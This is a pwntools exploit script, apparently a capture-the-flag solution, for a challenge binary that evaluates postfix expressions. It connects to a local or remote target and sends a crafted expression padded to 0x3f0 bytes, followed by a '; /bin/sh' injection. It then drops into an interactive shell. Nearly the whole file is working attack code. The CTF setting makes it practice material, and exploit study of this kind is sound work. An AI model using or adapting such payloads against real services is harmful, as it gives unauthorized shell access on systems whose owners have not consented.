from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chal_patched"
exe = context.binary = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]), ssl=True)
    return process(_path)

chall = conn()

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    payload = b'+ + 0 + + * + * + * + * * + + + 0 * 39056 + + '
    payload += b' ' * (0x3f0 - len(payload)) + b'0x ; /bin/sh\x00'
    _sendline(b'expression(e.g. 9 6 - 11 *):', payload)
    check()

if __name__ == "__main__":
    main()
